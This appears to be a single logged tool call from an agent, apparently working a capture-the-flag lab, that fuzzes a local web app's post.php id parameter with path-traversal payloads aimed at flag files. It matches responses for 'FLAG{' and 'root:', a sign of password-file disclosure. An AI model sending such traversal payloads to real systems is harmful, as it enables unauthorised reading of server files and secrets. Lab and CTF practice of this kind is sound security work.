# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":400,"max-requests":8,"regexp-match":"Post not found|Script Kiddie|FLAG\\{|root:","url":"http://127.0.0.1:32875/post.php?id={{params(payload)}}","variables":{"payload":["../../ScriptKiddie.php","../../../ScriptKiddie.php","../../../../../ScriptKiddie.php","../../FLAG.php","../Flag.php","../FLAG.php.","../FLAG.PHP","../flag.PHP"]}},"identifier":"lfi_deep_prefix_known_file"}
```

